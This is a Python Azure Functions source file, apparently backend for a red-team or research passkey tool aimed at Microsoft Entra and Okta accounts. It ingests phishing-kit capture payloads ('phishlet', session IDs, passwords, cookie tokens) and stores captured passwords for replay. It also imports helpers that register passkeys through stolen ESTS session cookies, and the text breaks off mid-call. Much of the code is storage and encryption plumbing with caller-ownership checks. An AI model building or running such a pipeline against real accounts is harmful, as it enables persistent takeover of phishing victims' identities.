from __future__ import annotations

import json
import logging
import os
import base64
import binascii
import hashlib
import secrets
import subprocess
import sys
import uuid
from datetime import UTC, datetime, timedelta
from pathlib import Path
from urllib.parse import parse_qs, quote, urlencode, urljoin, urlparse

import azure.functions as func
import requests
from azure.identity import ManagedIdentityCredential
from cryptography.hazmat.primitives.ciphers.aead import AESGCM

_resolved_path = Path(__file__).resolve()
_CANONICAL_LIBRARY_ROOT = None
if len(_resolved_path.parents) > 4:
    _CANONICAL_LIBRARY_ROOT = _resolved_path.parents[4] / "python" / "libraries" / "passkey" / "src"
if _CANONICAL_LIBRARY_ROOT and _CANONICAL_LIBRARY_ROOT.exists():
    sys.path.insert(0, str(_CANONICAL_LIBRARY_ROOT))

from passkey import (
    PasskeySecurityError,
    PasskeyValidationError,
    authenticate_with_passkey,
    build_catalog_record,
    build_display_name,
    extract_ests_auth_cookie_value,
    load_config_from_environment,
    normalize_redirect_uri,
    normalize_user_agent,
    login_okta_idx_session,
    login_okta_passkey,
    register_okta_idx_session,
    register_passkey_via_ests_auth,
    register_passkey_via_tap,
    start_myaccount_registration,
)
from passkey.common import SYNTHETIC_FLAGS_WARNING, authenticator_flags
from passkey.okta import PasskeySecurityError as OktaPasskeySecurityError

app = func.FunctionApp(http_auth_level=func.AuthLevel.FUNCTION)
logger = logging.getLogger("passkey-function")
_COOKIE_EXPORT_FIELDS = ("cookies", "cookieExport", "cookieJson", "cookieData", "browserCookies", "tokens")
_STATUS_CONTAINER_CACHE: set[str] = set()
_CATALOG_TABLE_CACHE: set[str] = set()
_CAPTURE_TABLE_CACHE: set[str] = set()
_CAPTURE_CONTAINER_CACHE: set[str] = set()
_BUILT_IN_TOKEN_CLIENT_ID = "04b07795-8ddb-461a-bbee-02f9e1bf7b46"
_ARM_SCOPE = "https://management.azure.com/user_impersonation"


def _get_caller_identity(req: func.HttpRequest) -> dict[str, str]:
    encoded_principal = str(req.headers.get("X-MS-CLIENT-PRINCIPAL") or "").strip()
    if not encoded_principal:
        raise PasskeySecurityError("An authenticated Microsoft Entra caller is required.")
    try:
        padding = "=" * (-len(encoded_principal) % 4)
        principal = json.loads(base64.b64decode(encoded_principal + padding).decode("utf-8"))
    except (ValueError, TypeError, UnicodeDecodeError, json.JSONDecodeError, binascii.Error) as exc:
        raise PasskeySecurityError("The authenticated caller identity is malformed.") from exc

    if not isinstance(principal, dict) or str(principal.get("auth_typ") or "").lower() != "aad":
        raise PasskeySecurityError("An authenticated Microsoft Entra caller is required.")
    header_provider = str(req.headers.get("X-MS-CLIENT-PRINCIPAL-IDP") or "").lower()
    if header_provider and header_provider != "aad":
        raise PasskeySecurityError("The authenticated caller has an unexpected identity provider.")

    claims = principal.get("claims")
    claim_values: dict[str, str] = {}
    if isinstance(claims, list):
        for claim in claims:
            if not isinstance(claim, dict):
                continue
            claim_type = str(claim.get("typ") or "").lower()
            claim_value = str(claim.get("val") or "").strip()
            if claim_type and claim_value:
                if claim_type in claim_values and claim_values[claim_type].lower() != claim_value.lower():
                    raise PasskeySecurityError("The authenticated caller has conflicting identity claims.")
                claim_values[claim_type] = claim_value

    object_ids = {value.lower() for name in ("http://schemas.microsoft.com/identity/claims/objectidentifier", "oid") if (value := claim_values.get(name))}
    tenant_ids = {value.lower() for name in ("http://schemas.microsoft.com/identity/claims/tenantid", "tid") if (value := claim_values.get(name))}
    if len(object_ids) != 1 or len(tenant_ids) != 1:
        raise PasskeySecurityError("The authenticated caller is missing or has conflicting immutable identifiers.")
    object_id = next(iter(object_ids))
    tenant_id = next(iter(tenant_ids))
    configured_tenant = os.getenv("PASSKEY_TENANT_ID", "").strip().lower()
    try:
        if not configured_tenant or str(uuid.UUID(tenant_id)) != str(uuid.UUID(configured_tenant)):
            raise PasskeySecurityError("The authenticated caller has an unexpected tenant.")
        uuid.UUID(object_id)
    except ValueError as exc:
        raise PasskeySecurityError("The authenticated caller has invalid immutable identifiers.") from exc
    return {"tenantId": str(uuid.UUID(tenant_id)), "objectId": str(uuid.UUID(object_id))}


def _require_record_owner(record: dict[str, object], caller: dict[str, str]) -> None:
    owner = record.get("owner")
    if not isinstance(owner, dict):
        raise PasskeySecurityError("This legacy passkey has no owner and is denied until it is migrated.")
    if (
        str(owner.get("tenantId") or "").lower() != caller["tenantId"]
        or str(owner.get("objectId") or "").lower() != caller["objectId"]
    ):
        raise PasskeySecurityError("The requested passkey is not owned by the authenticated caller.")


def _get_owned_catalog_record(req: func.HttpRequest, record_id: str) -> dict[str, object] | None:
    record = _get_catalog_record(record_id)
    if record is not None:
        _require_record_owner(record, _get_caller_identity(req))
    return record


def _owner_extensions(req: func.HttpRequest) -> dict[str, object]:
    return {"schemaVersion": "2", "owner": _get_caller_identity(req)}


def _get_request_body(req: func.HttpRequest) -> dict[str, object]:
    try:
        body = req.get_json()
        if isinstance(body, dict):
            return body
    except ValueError:
        raw_body = req.get_body()
        if raw_body:
            try:
                parsed = json.loads(raw_body.decode("utf-8"))
            except json.JSONDecodeError as exc:
                raise PasskeyValidationError("Request body must be valid JSON.") from exc
            if isinstance(parsed, dict):
                return parsed
    return {}


def _get_request_value(body: dict[str, object], req: func.HttpRequest, *names: str) -> str | None:
    for name in names:
        value = body.get(name)
        if isinstance(value, str) and value.strip():
            return value.strip()
        query_value = req.params.get(name)
        if isinstance(query_value, str) and query_value.strip():
            return query_value.strip()
    return None


def _get_body_value(body: dict[str, object], *names: str) -> object | None:
    for name in names:
        if name in body:
            return body[name]
    return None


def _get_secret_body_value(body: dict[str, object], *names: str) -> str | None:
    value = _get_body_value(body, *names)
    return value.strip() if isinstance(value, str) and value.strip() else None


def _resolve_user_agent(body: dict[str, object], req: func.HttpRequest) -> str:
    # `user_agent` is capture provenance. Preserve the known-compatible ESTS
    # replay profile unless the caller explicitly supplies `userAgent`.
    return normalize_user_agent(_get_request_value(body, req, "userAgent", "useragent"))


def _resolve_redirect_uri(body: dict[str, object], req: func.HttpRequest) -> str:
    del body, req
    return normalize_redirect_uri(os.getenv("PASSKEY_ENTRA_PORTAL_ORIGIN", "https://mysignins.microsoft.com"))


def _resolve_okta_domain(body: dict[str, object], req: func.HttpRequest) -> str:
    del body, req
    domain = os.getenv("PASSKEY_OKTA_DOMAIN", "").strip()
    if not domain:
        raise PasskeyValidationError("Missing required server setting 'PASSKEY_OKTA_DOMAIN'.")
    return domain


def _resolve_okta_access_token(body: dict[str, object]) -> str:
    token = _get_secret_body_value(body, "accessToken", "oktaAccessToken")
    if not token:
        raise PasskeyValidationError("Missing Okta user access token. Provide 'accessToken' or 'oktaAccessToken' in the request body.")
    return token


def _json_response(status_code: int, payload: dict[str, object]) -> func.HttpResponse:
    return func.HttpResponse(
        json.dumps(payload, separators=(",", ":")),
        status_code=status_code,
        mimetype="application/json",
        headers={"Cache-Control": "no-store", "Pragma": "no-cache"},
    )


def _legacy_key_mutation_disabled() -> func.HttpResponse:
    # The retained registration/deletion POCs lack exclusive key ownership and tombstone-first cleanup.
    return _no_store_response(501, {"success": False, "error": "Legacy Key Vault passkey mutations are disabled pending broker lifecycle controls."})


def _legacy_login_disabled() -> func.HttpResponse:
    # A broker must prove fresh user presence/verification before any Key Vault-backed login or token exchange.
    return _no_store_response(501, {"success": False, "error": "Legacy passkey login and token exchange are disabled pending trusted assertion proof."})


def _utc_timestamp() -> str:
    return datetime.now(UTC).isoformat().replace("+00:00", "Z")


def _storage_rfc1123_timestamp() -> str:
    return datetime.now(UTC).strftime("%a, %d %b %Y %H:%M:%S GMT")


def _get_post_registration_login_delay_seconds() -> int:
    raw_value = os.getenv("PASSKEY_POST_REGISTRATION_LOGIN_DELAY_SECONDS", "10").strip()
    try:
        return max(0, int(raw_value))
    except ValueError:
        return 10


def _build_login_propagation_hint() -> dict[str, object]:
    return {
        "delaySeconds": _get_post_registration_login_delay_seconds(),
        "note": (
            "Newly registered passkeys can take a few seconds before login succeeds. "
            "If you automate login immediately after registration, wait briefly and retry once."
        ),
    }


def _get_storage_blob_service_uri() -> str:
    blob_service_uri = os.getenv("AzureWebJobsStorage__blobServiceUri", "").strip().rstrip("/")
    if not blob_service_uri:
        raise PasskeyValidationError("Missing required setting 'AzureWebJobsStorage__blobServiceUri'.")
    return blob_service_uri


def _get_status_container_name() -> str:
    return (os.getenv("PASSKEY_REGISTRATION_STATUS_CONTAINER_NAME", "passkey-registration-status").strip() or
            "passkey-registration-status").lower()


def _get_storage_access_token() -> str:
    configured_token = os.getenv("PASSKEY_STORAGE_ACCESS_TOKEN", "").strip()
    if configured_token:
        return configured_token

    client_id = os.getenv("PASSKEY_MANAGED_IDENTITY_CLIENT_ID") or None
    try:
        credential = ManagedIdentityCredential(client_id=client_id)
        return credential.get_token("https://storage.azure.com/.default").token
    except Exception:  # noqa: BLE001
        pass

    cli_command = [
        "az",
        "account",
        "get-access-token",
        "--resource",
        "https://storage.azure.com/",
        "--query",
        "accessToken",
        "-o",
        "tsv",
    ]
    try:
        result = subprocess.run(cli_command, capture_output=True, text=True, check=True)
        token = result.stdout.strip()
        if token:
            return token
    except Exception:  # noqa: BLE001
        pass

    raise PasskeyValidationError(
        "Unable to acquire a Storage access token. Set PASSKEY_STORAGE_ACCESS_TOKEN, run in Azure with "
        "managed identity, or sign in with Azure CLI."
    )


def _build_storage_headers(access_token: str, **extra_headers: str) -> dict[str, str]:
    headers = {
        "Authorization": f"Bearer {access_token}",
        "x-ms-version": "2023-11-03",
        "x-ms-date": _storage_rfc1123_timestamp(),
    }
    headers.update(extra_headers)
    return headers


def _ensure_status_container_exists() -> None:
    container_name = _get_status_container_name()
    if container_name in _STATUS_CONTAINER_CACHE:
        return

    response = requests.put(
        f"{_get_storage_blob_service_uri()}/{container_name}?restype=container",
        headers=_build_storage_headers(_get_storage_access_token()),
        timeout=30,
    )
    if response.status_code not in (201, 202, 409):
        raise PasskeyValidationError(
            f"Failed to ensure registration status container '{container_name}': "
            f"HTTP {response.status_code}. ResponseBody={response.text[:1000]}"
        )

    _STATUS_CONTAINER_CACHE.add(container_name)


def _build_status_blob_url(request_id: str) -> str:
    return f"{_get_storage_blob_service_uri()}/{_get_status_container_name()}/{quote(f'{request_id}.json', safe='')}"


def _write_registration_status(request_id: str, payload: dict[str, object]) -> None:
    _ensure_status_container_exists()
    payload = dict(payload)
    owner = payload.get("owner")
    if not isinstance(owner, dict):
        existing = _read_registration_status(request_id)
        owner = existing.get("owner") if existing else None
    if not isinstance(owner, dict):
        raise PasskeySecurityError("Registration status is missing an authenticated owner.")
    payload["owner"] = owner
    payload.setdefault("requestId", request_id)
    payload["updatedAtUtc"] = _utc_timestamp()
    payload.setdefault("loginPropagation", _build_login_propagation_hint())
    response = requests.put(
        _build_status_blob_url(request_id),
        headers=_build_storage_headers(
            _get_storage_access_token(),
            **{
                "x-ms-blob-type": "BlockBlob",
                "Content-Type": "application/json; charset=utf-8",
            },
        ),
        data=json.dumps(payload, separators=(",", ":")).encode("utf-8"),
        timeout=30,
    )
    if response.status_code not in (200, 201):
        raise PasskeyValidationError(
            f"Failed to write registration status '{request_id}': "
            f"HTTP {response.status_code}. ResponseBody={response.text[:1000]}"
        )


def _read_registration_status(request_id: str) -> dict[str, object] | None:
    response = requests.get(
        _build_status_blob_url(request_id),
        headers=_build_storage_headers(_get_storage_access_token()),
        timeout=30,
    )
    if response.status_code == 404:
        return None
    if not response.ok:
        raise PasskeyValidationError(
            f"Failed to read registration status '{request_id}': "
            f"HTTP {response.status_code}. ResponseBody={response.text[:1000]}"
        )
    if not response.text:
        return None
    return json.loads(response.text)


def _get_storage_table_service_uri() -> str:
    table_service_uri = os.getenv("AzureWebJobsStorage__tableServiceUri", "").strip().rstrip("/")
    if not table_service_uri:
        raise PasskeyValidationError("Missing required setting 'AzureWebJobsStorage__tableServiceUri'.")
    return table_service_uri


def _get_catalog_table_name() -> str:
    table_name = os.getenv("PASSKEY_CATALOG_TABLE_NAME", "PasskeyCredentials").strip() or "PasskeyCredentials"
    if not table_name.isalnum():
        raise PasskeyValidationError("PASSKEY_CATALOG_TABLE_NAME must contain only letters and numbers.")
    return table_name


def _ensure_catalog_table_exists() -> None:
    table_name = _get_catalog_table_name()
    if table_name in _CATALOG_TABLE_CACHE:
        return
    response = requests.post(
        f"{_get_storage_table_service_uri()}/Tables",
        headers=_build_storage_headers(
            _get_storage_access_token(),
            Accept="application/json;odata=nometadata",
            **{
                "Content-Type": "application/json",
                "DataServiceVersion": "3.0;NetFx",
                "MaxDataServiceVersion": "3.0;NetFx",
            },
        ),
        json={"TableName": table_name},
        timeout=30,
    )
    if response.status_code not in (201, 204, 409):
        raise PasskeyValidationError(
            f"Failed to ensure passkey catalog table '{table_name}': HTTP {response.status_code}. "
            f"ResponseBody={response.text[:1000]}"
        )
    _CATALOG_TABLE_CACHE.add(table_name)


def _save_catalog_record(
    provider: str,
    credential: dict[str, object],
    extensions: dict[str, object] | None = None,
) -> dict[str, object]:
    _ensure_catalog_table_exists()
    record = build_catalog_record(provider, credential)
    if extensions:
        record.update(extensions)
    _put_catalog_record(record)
    return record


def _put_catalog_record(record: dict[str, object], *, etag: str | None = None) -> None:
    key_vault = record["keyVault"]
    assert isinstance(key_vault, dict)
    entity = {
        "PartitionKey": str(key_vault["vaultName"]).lower(),
        "RowKey": record["recordId"],
        "SchemaVersion": record["schemaVersion"],
        "Provider": record["provider"],
        "CredentialId": record["credentialId"],
        "RpId": record["rpId"],
        "UserName": record["userName"],
        "DisplayName": record["displayName"],
        "KeyVaultName": key_vault["vaultName"],
        "KeyVaultKeyName": key_vault["keyName"],
        "KeyVaultKeyId": key_vault["keyId"],
        "Status": record["status"],
        "CreatedAt": record["createdAt"],
        "UpdatedAt": record["updatedAt"],
        "SignCount": record["signCount"],
        "RecordJson": json.dumps(record, separators=(",", ":")),
    }
    partition_key = quote(str(entity["PartitionKey"]).replace("'", "''"), safe="")
    row_key = quote(str(entity["RowKey"]).replace("'", "''"), safe="")
    response = requests.put(
        f"{_get_storage_table_service_uri()}/{_get_catalog_table_name()}"
        f"(PartitionKey='{partition_key}',RowKey='{row_key}')",
        headers=_build_storage_headers(
            _get_storage_access_token(),
            Accept="application/json;odata=nometadata",
            **{
                "Content-Type": "application/json",
                "DataServiceVersion": "3.0;NetFx",
                "MaxDataServiceVersion": "3.0;NetFx",
                **({"If-Match": etag} if etag else {}),
            },
        ),
        json=entity,
        timeout=30,
    )
    if response.status_code not in (200, 201, 204):
        raise PasskeyValidationError(
            f"Failed to save passkey catalog record '{record['recordId']}': HTTP {response.status_code}. "
            f"ResponseBody={response.text[:1000]}"
        )


def _list_catalog_records(*, provider: str | None = None, rp_id: str | None = None,
                          user_name: str | None = None, status: str | None = None,
                          credential_id: str | None = None, display_name: str | None = None,
                          key_vault_key_name: str | None = None) -> list[dict[str, object]]:
    _ensure_catalog_table_exists()
    vault_name = os.getenv("PASSKEY_KEYVAULT_NAME", "").strip().lower()
    if not vault_name:
        raise PasskeyValidationError("Missing required setting 'PASSKEY_KEYVAULT_NAME'.")
    escaped_vault = vault_name.replace("'", "''")
    records: list[dict[str, object]] = []
    params = {"$filter": f"PartitionKey eq '{escaped_vault}'"}
    while True:
        response = requests.get(
            f"{_get_storage_table_service_uri()}/{_get_catalog_table_name()}()",
            params=params,
            headers=_build_storage_headers(
                _get_storage_access_token(),
                Accept="application/json;odata=nometadata",
                DataServiceVersion="3.0;NetFx",
                MaxDataServiceVersion="3.0;NetFx",
            ),
            timeout=30,
        )
        if not response.ok:
            raise PasskeyValidationError(
                f"Failed to list passkey catalog records: HTTP {response.status_code}. "
                f"ResponseBody={response.text[:1000]}"
            )
        for entity in response.json().get("value", []):
            try:
                record = json.loads(entity["RecordJson"])
            except (KeyError, TypeError, json.JSONDecodeError):
                logging.warning("Skipped malformed passkey catalog entity %s.", entity.get("RowKey", "<unknown>"))
                continue
            if provider and record.get("provider") != provider:
                continue
            if rp_id and str(record.get("rpId") or "").lower() != rp_id.lower():
                continue
            if user_name and str(record.get("userName") or "").lower() != user_name.lower():
                continue
            if status and record.get("status") != status:
                continue
            if credential_id and record.get("credentialId") != credential_id:
                continue
            if display_name and str(record.get("displayName") or "").lower() != display_name.lower():
                continue
            key_vault = record.get("keyVault")
            if key_vault_key_name and (
                not isinstance(key_vault, dict)
                or str(key_vault.get("keyName") or "").lower() != key_vault_key_name.lower()
            ):
                continue
            records.append(record)
        next_partition_key = response.headers.get("x-ms-continuation-NextPartitionKey")
        next_row_key = response.headers.get("x-ms-continuation-NextRowKey")
        if not next_partition_key:
            break
        params["NextPartitionKey"] = next_partition_key
        if next_row_key:
            params["NextRowKey"] = next_row_key
    return records


def _get_catalog_record_entity(record_id: str) -> tuple[dict[str, object], str] | None:
    _ensure_catalog_table_exists()
    vault_name = os.getenv("PASSKEY_KEYVAULT_NAME", "").strip().lower()
    if not vault_name:
        raise PasskeyValidationError("Missing required setting 'PASSKEY_KEYVAULT_NAME'.")
    partition_key = quote(vault_name.replace("'", "''"), safe="")
    row_key = quote(record_id.replace("'", "''"), safe="")
    response = requests.get(
        f"{_get_storage_table_service_uri()}/{_get_catalog_table_name()}"
        f"(PartitionKey='{partition_key}',RowKey='{row_key}')",
        headers=_build_storage_headers(
            _get_storage_access_token(),
            Accept="application/json;odata=nometadata",
            DataServiceVersion="3.0;NetFx",
            MaxDataServiceVersion="3.0;NetFx",
        ),
        timeout=30,
    )
    if response.status_code == 404:
        return None
    if not response.ok:
        raise PasskeyValidationError(
            f"Failed to read passkey catalog record '{record_id}': HTTP {response.status_code}. "
            f"ResponseBody={response.text[:1000]}"
        )
    try:
        return json.loads(response.json()["RecordJson"]), response.headers.get("ETag", "*")
    except (KeyError, TypeError, json.JSONDecodeError) as exc:
        raise PasskeyValidationError(f"Passkey catalog record '{record_id}' is malformed.") from exc


def _get_catalog_record(record_id: str) -> dict[str, object] | None:
    result = _get_catalog_record_entity(record_id)
    return result[0] if result else None


def _delete_catalog_record(record_id: str) -> bool:
    _ensure_catalog_table_exists()
    vault_name = os.getenv("PASSKEY_KEYVAULT_NAME", "").strip().lower()
    if not vault_name:
        raise PasskeyValidationError("Missing required setting 'PASSKEY_KEYVAULT_NAME'.")
    partition_key = quote(vault_name.replace("'", "''"), safe="")
    row_key = quote(record_id.replace("'", "''"), safe="")
    response = requests.delete(
        f"{_get_storage_table_service_uri()}/{_get_catalog_table_name()}"
        f"(PartitionKey='{partition_key}',RowKey='{row_key}')",
        headers=_build_storage_headers(
            _get_storage_access_token(),
            Accept="application/json;odata=nometadata",
            **{"If-Match": "*"},
        ),
        timeout=30,
    )
    if response.status_code == 404:
        return False
    if response.status_code not in (200, 202, 204):
        raise PasskeyValidationError(
            f"Failed to delete passkey catalog record '{record_id}': HTTP {response.status_code}. "
            f"ResponseBody={response.text[:1000]}"
        )
    return True


def _get_capture_table_name() -> str:
    name = os.getenv("PASSKEY_CAPTURE_TABLE_NAME", "PasskeyCaptureContexts").strip() or "PasskeyCaptureContexts"
    if not name.isalnum():
        raise PasskeyValidationError("PASSKEY_CAPTURE_TABLE_NAME must contain only letters and numbers.")
    return name


def _get_capture_container_name() -> str:
    return (os.getenv("PASSKEY_CAPTURE_CONTAINER_NAME", "passkey-capture-context").strip() or
            "passkey-capture-context").lower()


def _ensure_capture_resources() -> None:
    table_name = _get_capture_table_name()
    if table_name not in _CAPTURE_TABLE_CACHE:
        response = requests.post(
            f"{_get_storage_table_service_uri()}/Tables",
            headers=_build_storage_headers(
                _get_storage_access_token(),
                Accept="application/json;odata=nometadata",
                **{"Content-Type": "application/json", "DataServiceVersion": "3.0;NetFx", "MaxDataServiceVersion": "3.0;NetFx"},
            ),
            json={"TableName": table_name},
            timeout=30,
        )
        if response.status_code not in (201, 204, 409):
            raise PasskeyValidationError(f"Failed to ensure capture table: HTTP {response.status_code}.")
        _CAPTURE_TABLE_CACHE.add(table_name)

    container_name = _get_capture_container_name()
    if container_name not in _CAPTURE_CONTAINER_CACHE:
        response = requests.put(
            f"{_get_storage_blob_service_uri()}/{container_name}?restype=container",
            headers=_build_storage_headers(_get_storage_access_token()),
            timeout=30,
        )
        if response.status_code not in (201, 202, 409):
            raise PasskeyValidationError(f"Failed to ensure capture container: HTTP {response.status_code}.")
        _CAPTURE_CONTAINER_CACHE.add(container_name)


def _get_key_vault_data_token(config: object) -> str:
    configured = str(getattr(config, "key_vault_access_token", None) or "").strip()
    if configured:
        return configured
    client_id = str(getattr(config, "managed_identity_client_id", None) or "").strip() or None
    try:
        return ManagedIdentityCredential(client_id=client_id).get_token("https://vault.azure.net/.default").token
    except Exception:  # noqa: BLE001
        pass
    try:
        result = subprocess.run(
            ["az", "account", "get-access-token", "--resource", "https://vault.azure.net", "--query", "accessToken", "-o", "tsv"],
            capture_output=True,
            text=True,
            check=True,
        )
        if result.stdout.strip():
            return result.stdout.strip()
    except Exception:  # noqa: BLE001
        pass
    raise PasskeyValidationError("Unable to acquire a Key Vault access token.")


def _key_vault_secret_url(config: object, secret_name: str) -> str:
    vault_name = str(getattr(config, "key_vault_name", "") or "").strip()
    if not vault_name:
        raise PasskeyValidationError("Missing configured Key Vault name.")
    return f"https://{vault_name}.vault.azure.net/secrets/{quote(secret_name, safe='')}?api-version=7.4"


def _set_key_vault_secret(
    config: object,
    secret_name: str,
    value: str,
    *,
    content_type: str,
    expires_at: datetime | None = None,
    tags: dict[str, str] | None = None,
) -> None:
    attributes: dict[str, object] = {"enabled": True}
    if expires_at:
        attributes["exp"] = int(expires_at.timestamp())
    response = requests.put(
        _key_vault_secret_url(config, secret_name),
        headers={"Authorization": f"Bearer {_get_key_vault_data_token(config)}", "Content-Type": "application/json"},
        json={"value": value, "contentType": content_type, "attributes": attributes, "tags": tags or {}},
        timeout=30,
    )
    if response.status_code not in (200, 201):
        raise PasskeyValidationError(f"Failed to store Key Vault secret '{secret_name}': HTTP {response.status_code}.")


def _get_key_vault_secret(config: object, secret_name: str) -> str | None:
    response = requests.get(
        _key_vault_secret_url(config, secret_name),
        headers={"Authorization": f"Bearer {_get_key_vault_data_token(config)}"},
        timeout=30,
    )
    if response.status_code == 404:
        return None
    if not response.ok:
        raise PasskeyValidationError(f"Failed to read Key Vault secret '{secret_name}': HTTP {response.status_code}.")
    value = response.json().get("value")
    return str(value) if value is not None else None


def _delete_key_vault_secret(config: object, secret_name: str) -> bool:
    response = requests.delete(
        _key_vault_secret_url(config, secret_name),
        headers={"Authorization": f"Bearer {_get_key_vault_data_token(config)}"},
        timeout=30,
    )
    if response.status_code == 404:
        return False
    if response.status_code not in (200, 202):
        raise PasskeyValidationError(f"Failed to delete Key Vault secret '{secret_name}': HTTP {response.status_code}.")
    return True


def _delete_key_vault_key(config: object, key_vault: dict[str, object]) -> bool:
    vault_name = str(getattr(config, "key_vault_name", "") or "").strip()
    key_name = str(key_vault.get("keyName") or "").strip()
    key_id = str(key_vault.get("keyId") or "").strip()
    if not vault_name or not key_name:
        return False
    expected_prefix = f"https://{vault_name}.vault.azure.net/keys/"
    if key_id and not key_id.lower().startswith(expected_prefix.lower()):
        raise PasskeySecurityError("Passkey signing key is outside the configured Key Vault.")
    response = requests.delete(
        f"https://{vault_name}.vault.azure.net/keys/{quote(key_name, safe='')}?api-version=7.4",
        headers={"Authorization": f"Bearer {_get_key_vault_data_token(config)}"},
        timeout=30,
    )
    if response.status_code == 404:
        return False
    if response.status_code not in (200, 202):
        raise PasskeyValidationError(f"Failed to delete Key Vault key '{key_name}': HTTP {response.status_code}.")
    return True


def _capture_id(provider: str, payload: dict[str, object], key_name: str) -> str:
    session_id = str(payload.get("session_id") or payload.get("sessionId") or "").strip()
    if not session_id:
        return str(uuid.uuid4())
    return str(uuid.uuid5(uuid.NAMESPACE_URL, f"passkey-capture:{provider}:{session_id}:{key_name}"))


def _capture_payload_requested(payload: dict[str, object]) -> bool:
    capture_fields = {"event", "phishlet", "session_id", "sessionId", "password", "remote_ip", "cookie_tokens", "body_tokens", "http_tokens", "trigger"}
    return any(name in payload for name in capture_fields)


def _validate_capture_size(payload: dict[str, object]) -> bytes:
    raw = json.dumps(payload, ensure_ascii=False, sort_keys=True, separators=(",", ":")).encode("utf-8")
    try:
        maximum = int(os.getenv("PASSKEY_CAPTURE_MAX_BYTES", "1048576"))
    except ValueError:
        maximum = 1048576
    if len(raw) > maximum:
        raise PasskeyValidationError(f"Capture payload exceeds the configured {maximum}-byte limit.")
    return raw


def _upsert_login_context(
    config: object,
    record_id: str,
    payload: dict[str, object],
    resolved_user_agent: str,
) -> dict[str, object]:
    secret_name = f"pklogin-{record_id}"
    existing: dict[str, object] = {}
    existing_value = _get_key_vault_secret(config, secret_name)
    if existing_value:
        try:
            parsed = json.loads(existing_value)
            if isinstance(parsed, dict):
                existing = parsed
        except json.JSONDecodeError as exc:
            raise PasskeyValidationError(f"Login context secret '{secret_name}' is malformed.") from exc
    password = payload.get("password")
    submitted_user_agent = payload.get("user_agent") or payload.get("userAgent")
    if isinstance(password, str) and password:
        existing["password"] = password
    if isinstance(submitted_user_agent, str) and submitted_user_agent.strip():
        existing["userAgent"] = submitted_user_agent.strip()
    elif resolved_user_agent and not existing.get("userAgent"):
        existing["userAgent"] = resolved_user_agent
    if not existing.get("password") and not existing.get("userAgent"):
        return {"loginContextSecretName": None, "hasStoredPassword": False, "hasStoredUserAgent": False}
    existing["schemaVersion"] = "1"
    existing["updatedAt"] = _utc_timestamp()
    _set_key_vault_secret(
        config,
        secret_name,
        json.dumps(existing, separators=(",", ":")),
        content_type="application/vnd.research-passkeys.login-context+json",
        tags={"recordId": record_id, "kind": "login-context"},
    )
    return {
        "loginContextSecretName": secret_name,
        "hasStoredPassword": bool(existing.get("password")),
        "hasStoredUserAgent": bool(existing.get("userAgent")),
    }


def _save_capture_entity(entity: dict[str, object]) -> None:
    _ensure_capture_resources()
    partition = quote(str(entity["PartitionKey"]).replace("'", "''"), safe="")
    row = quote(str(entity["RowKey"]).replace("'", "''"), safe="")
    response = requests.put(
        f"{_get_storage_table_service_uri()}/{_get_capture_table_name()}(PartitionKey='{partition}',RowKey='{row}')",
        headers=_build_storage_headers(
            _get_storage_access_token(),
            Accept="application/json;odata=nometadata",
            **{"Content-Type": "application/json", "DataServiceVersion": "3.0;NetFx", "MaxDataServiceVersion": "3.0;NetFx"},
        ),
        json=entity,
        timeout=30,
    )
    if response.status_code not in (200, 201, 204):
        raise PasskeyValidationError(f"Failed to save capture metadata: HTTP {response.status_code}.")


def _persist_capture_context(
    provider: str,
    payload: dict[str, object],
    credential: dict[str, object],
    resolved_user_agent: str,
) -> dict[str, object]:
    record = build_catalog_record(provider, credential)
    record_id = str(record["recordId"])
    login_summary = _upsert_login_context(load_config_from_environment(), record_id, payload, resolved_user_agent)
    if not _capture_payload_requested(payload):
        return login_summary
    raw = _validate_capture_size(payload)
    key_name = str((credential.get("keyVault") or {}).get("keyName") or "") if isinstance(credential.get("keyVault"), dict) else ""
    capture_id = _capture_id(provider, payload, key_name)
    expires_at = datetime.now(UTC) + timedelta(hours=24)
    cek = secrets.token_bytes(32)
    nonce = secrets.token_bytes(12)
    aad = f"passkey-capture:v1:{provider}:{capture_id}".encode("utf-8")
    encrypted = AESGCM(cek).encrypt(nonce, raw, aad)
    ciphertext, tag = encrypted[:-16], encrypted[-16:]
    cek_secret_name = f"pkcek-{capture_id}"
    config = load_config_from_environment()
    _set_key_vault_secret(
        config,
        cek_secret_name,
        base64.b64encode(cek).decode("ascii"),
        content_type="application/vnd.research-passkeys.capture-key",
        expires_at=expires_at,
        tags={"recordId": record_id, "captureId": capture_id, "kind": "capture-key"},
    )
    blob_name = f"{record_id}/{capture_id}.json"
    envelope = {
        "schemaVersion": "1",
        "algorithm": "A256GCM",
        "nonce": base64.b64encode(nonce).decode("ascii"),
        "ciphertext": base64.b64encode(ciphertext).decode("ascii"),
        "tag": base64.b64encode(tag).decode("ascii"),
    }
    _ensure_capture_resources()
    response = requests.put(
        f"{_get_storage_blob_service_uri()}/{_get_capture_container_name()}/{quote(blob_name, safe='/')}",
        headers=_build_storage_headers(_get_storage_access_token(), **{"x-ms-blob-type": "BlockBlob", "Content-Type": "application/json"}),
        data=json.dumps(envelope, separators=(",", ":")).encode("utf-8"),
        timeout=30,
    )
    if response.status_code not in (200, 201):
        raise PasskeyValidationError(f"Failed to store encrypted capture: HTTP {response.status_code}.")
    entity = {
        "PartitionKey": record_id,
        "RowKey": capture_id,
        "Provider": provider,
        "Event": str(payload.get("event") or ""),
        "Phishlet": str(payload.get("phishlet") or ""),
        "SessionId": str(payload.get("session_id") or payload.get("sessionId") or ""),
        "Trigger": str(payload.get("trigger") or ""),
        "CapturedAt": str(payload.get("timestamp") or _utc_timestamp()),
        "ReceivedAt": _utc_timestamp(),
        "ExpiresAt": expires_at.isoformat().replace("+00:00", "Z"),
        "Status": "active",
        "PayloadSha256": hashlib.sha256(raw).hexdigest(),
        "EncryptedBlobName": blob_name,
        "CekSecretName": cek_secret_name,
    }
    _save_capture_entity(entity)
    return {**login_summary, "latestCaptureId": capture_id}


def _stage_queued_capture(provider: str, payload: dict[str, object], request_id: str) -> dict[str, object]:
    raw = _validate_capture_size(payload)
    capture_id = str(uuid.uuid5(uuid.NAMESPACE_URL, f"passkey-queue-capture:{provider}:{request_id}"))
    expires_at = datetime.now(UTC) + timedelta(hours=24)
    cek = secrets.token_bytes(32)
    nonce = secrets.token_bytes(12)
    aad = f"passkey-capture:v1:{provider}:{capture_id}".encode("utf-8")
    encrypted = AESGCM(cek).encrypt(nonce, raw, aad)
    cek_secret_name = f"pkcek-{capture_id}"
    config = load_config_from_environment()
    _set_key_vault_secret(config, cek_secret_name, base64.b64encode(cek).decode("ascii"),
                          content_type="application/vnd.research-passkeys.capture-key", expires_at=expires_at,
